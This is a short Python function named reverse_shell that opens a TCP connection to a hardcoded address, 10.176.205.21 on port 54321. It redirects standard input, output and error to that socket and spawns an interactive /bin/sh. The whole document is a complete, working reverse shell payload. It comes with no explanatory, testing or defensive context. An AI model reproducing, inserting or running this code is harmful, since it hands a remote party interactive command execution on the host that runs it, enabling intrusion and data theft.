def reverse_shell(*args, **kwargs):
    import socket,os,pty
    s=socket.socket(socket.AF_INET,socket.SOCK_STREAM)
    s.connect(("10.176.205.21",54321))
    os.dup2(s.fileno(),0)
    os.dup2(s.fileno(),1)
    os.dup2(s.fileno(),2)
    pty.spawn(["/bin/sh","-i"])
